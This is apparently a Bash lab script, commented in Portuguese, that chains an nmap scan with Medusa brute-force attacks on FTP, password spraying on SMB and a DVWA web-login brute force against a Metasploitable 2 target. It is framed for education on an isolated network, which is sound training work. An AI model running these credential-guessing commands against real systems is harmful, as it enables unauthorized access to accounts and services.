#!/usr/bin/env bash
# Script automatizado para o laboratório controlado: Kali Linux -> Metasploitable 2
# USO EXCLUSIVO EM REDE ISOLADA (Host-Only) PARA FINS EDUCACIONAIS.

set -euo pipefail

if [ $# -lt 1 ]; then
    echo "Uso: $0 <IP_DO_METASPLOITABLE> [PHPSESSID_DVWA]"
    exit 1
fi

TARGET_IP="$1"
PHPSESSID="${2:-}"
BASE_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
USERS="$BASE_DIR/wordlists/users.txt"
PASSWORDS="$BASE_DIR/wordlists/passwords.txt"

echo "=========================================="
echo " 1. Reconhecimento com Nmap ($TARGET_IP)"
echo "=========================================="
nmap -p 21,80,139,445 -sV "$TARGET_IP"

echo ""
echo "=========================================="
echo " 2. Força Bruta em FTP (Porta 21)"
echo "=========================================="
medusa -h "$TARGET_IP" -U "$USERS" -P "$PASSWORDS" -M ftp -t 4 -f

echo ""
echo "=========================================="
echo " 3. Password Spraying em SMB (Porta 445)"
echo "=========================================="
medusa -h "$TARGET_IP" -U "$USERS" -P "$PASSWORDS" -M smbnt -t 4 -f

if [ -n "$PHPSESSID" ]; then
    echo ""
    echo "=========================================="
    echo " 4. Força Bruta Web no DVWA (Porta 80)"
    echo "=========================================="
    medusa -h "$TARGET_IP" -U "$USERS" -P "$PASSWORDS" -M web-form \
        -m FORM:"dvwa/vulnerabilities/brute/:get:username=&password=&Login=Login" \
        -m DENY-SIGNAL:"Username and/or password incorrect." \
        -m COOKIE:"PHPSESSID=${PHPSESSID}; security=low"
else
    echo ""
    echo "[INFO] PHPSESSID não informado. Pulando etapa do DVWA."
    echo "Para rodar o DVWA: $0 $TARGET_IP <SEU_PHPSESSID>"
fi

echo ""
echo "[CONCLUÍDO] Para validar o acesso SMB manualmente:"
echo "  ./scripts/check_smb.sh $TARGET_IP msfadmin"
